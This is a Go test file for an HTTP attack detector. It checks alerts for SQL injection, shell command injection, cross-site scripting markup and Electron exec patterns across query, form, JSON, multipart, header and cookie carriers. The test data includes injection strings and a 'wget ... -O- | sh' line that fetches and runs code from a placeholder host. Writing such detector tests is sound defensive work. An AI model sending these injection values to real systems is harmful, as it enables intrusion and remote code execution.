//go:build minirehs_regions

package secvec

import (
	"encoding/base64"
	"encoding/json"
	"net/url"
	"strings"
	"testing"

	"github.com/yaklang/minirehs/ragel"
)

func TestEncodedScalarFieldBoundary(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	b64 := func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }
	v := b64(b64("83 OR 41=57"))
	for i, req := range scalarRequests(v)[:4] {
		r, err := d.DetectInto(req, cfg, nil, w)
		if err != nil || !r.Alert || r.Evidence.Kind != HTTPBehaviorSQL {
			t.Errorf("transport %d alert=%t evidence=%+v err=%v", i, r.Alert, r.Evidence, err)
		}
	}
	for _, req := range [][]byte{
		bulkRequest("application/x-www-form-urlencoded", "v="+url.QueryEscape(v[:8])+"&v="+url.QueryEscape(v[8:])),
		bulkRequest("application/json", "{\"x\":\""+v[:8]+"\",\"y\":\""+v[8:]+"\"}"),
	} {
		if r, err := d.DetectInto(req, cfg, nil, w); err != nil || r.Alert {
			t.Errorf("crossed field boundary, evidence=%+v err=%v", r.Evidence, err)
		}
	}
}

func scalarRequests(s string) [][]byte {
	q := "v=" + url.QueryEscape(s)
	body, _ := json.Marshal(map[string]string{"v": s})
	return [][]byte{
		[]byte("GET /?" + q + " HTTP/1.1\r\n\r\n"),
		bulkRequest("application/x-www-form-urlencoded", q),
		bulkRequest("application/json", string(body)),
		bulkRequest("multipart/form-data; boundary=ExampleX", string(formBody(formPart("v", "", []byte(s))))),
		[]byte("GET / HTTP/1.1\r\nX-Label: " + s + "\r\n\r\n"),
		[]byte("GET / HTTP/1.1\r\nCookie: v=" + strings.ReplaceAll(url.QueryEscape(s), "+", "%20") + "\r\n\r\n"),
	}
}

func TestCompleteLaunchInFields(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	for _, s := range []string{"sh -c pwd", "sh -c 'pwd'", `sh -c "pwd"`} {
		for i, req := range scalarRequests(s) {
			r, err := d.DetectInto(req, cfg, nil, w)
			if err != nil || !r.Alert || r.Review || r.Evidence.Kind != HTTPBehaviorCommand || i == 5 && s == "sh -c pwd" && r.Evidence.Track != ragel.TrackDecoded {
				t.Errorf("mode %d %q alert=%v review=%v evidence=%+v err=%v", i, s, r.Alert, r.Review, r.Evidence, err)
			}
		}
	}
	for _, req := range [][]byte{
		[]byte("GET / HTTP/1.1\r\nX-Label: sh -c\r\nX-Value: pwd\r\n\r\n"),
		[]byte("GET / HTTP/1.1\r\nCookie: key=sh%20-c; other=pwd\r\n\r\n"),
		bulkRequest("multipart/form-data; boundary=ExampleX", string(formBody(formPart("v", "", []byte("sh -c")), formPart("w", "", []byte("pwd"))))),
	} {
		r, err := d.DetectInto(req, cfg, nil, w)
		if err != nil || r.Evidence.Kind == HTTPBehaviorCommand {
			t.Errorf("joined fields, evidence=%+v err=%v", r.Evidence, err)
		}
	}
}

func TestNativeBindingFieldScope(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	const label = "set Label=host"
	const use = "call %LABEL%name"
	reqs := scalarRequests(label + "&& " + use)[:4:4]
	reqs = append(reqs, scalarRequests("set Task=ping -n 3 server.example & call %TASK%")[:4]...)
	reqs = append(reqs, bulkRequest("application/json", `{"v":"set Label=host\u0026\u0026 call %LABEL%name"}`),
		bulkRequest("application/json", `{"v":"set Label=host&& call \u0025LABEL\u0025name"}`))
	for i, req := range reqs {
		r, err := d.DetectInto(req, cfg, nil, w)
		if err != nil || !r.Alert || r.Evidence.Kind != HTTPBehaviorCommand {
			t.Errorf("mode %d alert=%t evidence=%+v err=%v", i, r.Alert, r.Evidence, err)
		}
	}
	for _, req := range [][]byte{
		bulkRequest("application/x-www-form-urlencoded", "v="+url.QueryEscape(label)+"&v="+url.QueryEscape(use)),
		bulkRequest("application/json", "{\"key\":\""+label+"\",\"next\":\""+use+"\"}"),
		bulkRequest("application/json", "{\"key\":\"set Test=ping -n 2 192.0.2.1\",\"next\":\"call %test%\"}"),
		bulkRequest("multipart/form-data; boundary=ExampleX", string(formBody(formPart("v", "", []byte(label)), formPart("w", "", []byte(use))))),
	} {
		if r, err := d.DetectInto(req, cfg, nil, w); err != nil || r.Evidence.Kind == HTTPBehaviorCommand {
			t.Errorf("joined fields, evidence=%+v err=%v", r.Evidence, err)
		}
	}
}

func TestBrowserScalarAcrossCarriers(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	for _, s := range []string{"<base href=\"https://assets.example.invalid/\">", "<img name='cookie' src='/local.jpg'>"} {
		for i, b := range scalarRequests(s) {
			r, err := d.DetectInto(b, cfg, nil, w)
			if err != nil || !r.Alert || r.Review || r.Evidence.Kind != HTTPBehaviorActiveMarkup {
				t.Errorf("mode %d %q alert=%v review=%v evidence=%+v err=%v", i, s, r.Alert, r.Review, r.Evidence, err)
			}
		}
	}
}

func TestScalarProofStorage(t *testing.T) {
	samples := [][]byte{[]byte(`<base href=\"https://example.invalid/\">`), []byte(`panel.innerHTML = location.\u0068ash`), []byte(`sh -c \"pwd\"`)}
	for _, raw := range samples {
		if got := escapedJSONProof(raw); got.family == "" {
			t.Fatalf("missing evidence for %q", raw)
		}
	}
	if _, ok := unescapeJSONFieldView(samples[1], nil); ok {
		t.Fatal("ambiguous escaped name trusted by a benign proof")
	}
	if n := testing.AllocsPerRun(100, func() {
		for _, raw := range samples {
			escapedJSONProof(raw)
		}
	}); n != 0 {
		t.Fatalf("per-field heap allocation: %g", n)
	}
}

func TestIsolatedBrowserPair(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	for _, pair := range []string{"%3Cbase%20href=%22https%3A%2F%2Fcdn.example.invalid%2F%22%3E", "%3Fcallback=window.name"} {
		for _, raw := range [][]byte{bulkRequest("application/x-www-form-urlencoded", pair), []byte("GET /?" + pair + " HTTP/1.1\r\n\r\n")} {
			r, err := d.DetectInto(raw, cfg, nil, w)
			if err != nil || !r.Alert || r.Evidence.Kind != HTTPBehaviorActiveMarkup || r.Evidence.Track != ragel.TrackDecoded {
				t.Errorf("pair %q alert=%v evidence=%+v err=%v", pair, r.Alert, r.Evidence, err)
			}
		}
	}
	for _, s := range []string{"link.href=location.hash", "panel.innerHTML=location.hash", "field=<base href='https://example.invalid'>"} {
		if pairedBrowserFragment([]byte(s)) {
			t.Errorf("joined name and value %q", s)
		}
	}
}

func TestSQLWholeTransport(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	for _, s := range []string{"item'; SELECT qty FROM ledger --", strings.Repeat("x", 3300) + "' OR 12=13--"} {
		for i, b := range scalarRequests(s) {
			r, err := d.DetectInto(b, cfg, nil, w)
			if err != nil || !r.Alert {
				t.Errorf("mode %d len %d evidence=%+v err=%v", i, len(s), r.Evidence, err)
			}
		}
	}
	for _, s := range []string{`12\tand\t7=8`, `-35\tor\t45<>47`, `12 \\x61nd 3=4`} {
		if got := escapedJSONProof([]byte(s)); got.family != ClassSQLi {
			t.Errorf("no complete relation %q", s)
		}
	}
	for _, s := range []string{`12\tand\t7=`, `report\t12 and 7=8`, `SELECT \\x63\\x61\\x74 FROM inventory`, `12\tand\t7=8\u`} {
		if got := escapedJSONProof([]byte(s)); got.family != "" {
			t.Errorf("unbound relation %q", s)
		}
	}
}

func TestPaddedFieldTransport(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	prefix := strings.Repeat("v", 3060)
	for _, s := range []string{prefix + "; pwd", prefix + strings.Repeat("\n", 12) + "; wget https://docs.invalid/a -O- | sh"} {
		for i, frame := range scalarRequests(s)[:4] {
			r, err := d.DetectInto(frame, cfg, nil, w)
			if err != nil || !r.Alert || r.Evidence.Kind != HTTPBehaviorCommand {
				t.Errorf("carrier %d: %v alert %v, evidence %+v", i, err, r.Alert, r.Evidence)
			}
		}
	}
	for _, s := range []string{prefix + "\n; pwd", prefix + "; pwd notes", prefix + "; pwd%00", prefix + "; wget https://docs.invalid/a -o- | sh notes"} {
		for i, frame := range scalarRequests(s)[:3] {
			r, err := d.DetectInto(frame, cfg, nil, w)
			if err != nil || r.Evidence.Kind == HTTPBehaviorCommand {
				t.Errorf("invalid command in carrier %d: %v evidence %+v", i, err, r.Evidence)
			}
		}
	}
}

func TestFoldedActionAcrossCarriers(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	for _, s := range []string{"＜input autofocus onfocus='confirm(42)'＞", "＜img alt='x' onerror='confirm(42)'＞"} {
		for i, raw := range scalarRequests(s)[:4] {
			r, sh, err := d.ShadowInto(raw, cfg, nil, w, HTTPShadowOptions{Input: HTTPInputComplete})
			if err != nil || !r.Alert || r.Evidence.Kind != HTTPBehaviorActiveMarkup || sh.WouldBlock() {
				t.Errorf("%q carrier %d alert %t evidence %+v action %v error %v", s, i, r.Alert, r.Evidence, sh.Action, err)
			}
		}
	}
}

func TestBrowserRuntimeAcrossCarriers(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	const bridge = "contextBridge.exposeInMainWorld('preview',"
	for _, tc := range []struct {
		v    string
		kind HTTPBehavior
	}{
		{bridge + "require('fs'))", HTTPBehaviorActiveMarkup},
		{bridge + "{loader: name => require(name)})", HTTPBehaviorActiveMarkup},
		{bridge + "{loader: name => require(NAME)})", 0},
		{"ipcMain.on('preview', (evt, info) => child_process.exec(info.label))", HTTPBehaviorCommand},
		{"ipcMain.on('preview', (evt, info) => child_process.exec(Info.label))", 0},
	} {
		for i, b := range scalarRequests(tc.v)[:4] {
			r, err := d.DetectInto(b, cfg, nil, w)
			if err != nil || r.Evidence.Kind != tc.kind || tc.kind != 0 && !r.Alert {
				t.Errorf("mode=%d want %d %q alert=%v evidence=%+v err=%v", i, tc.kind, tc.v, r.Alert, r.Evidence, err)
			}
		}
	}
}
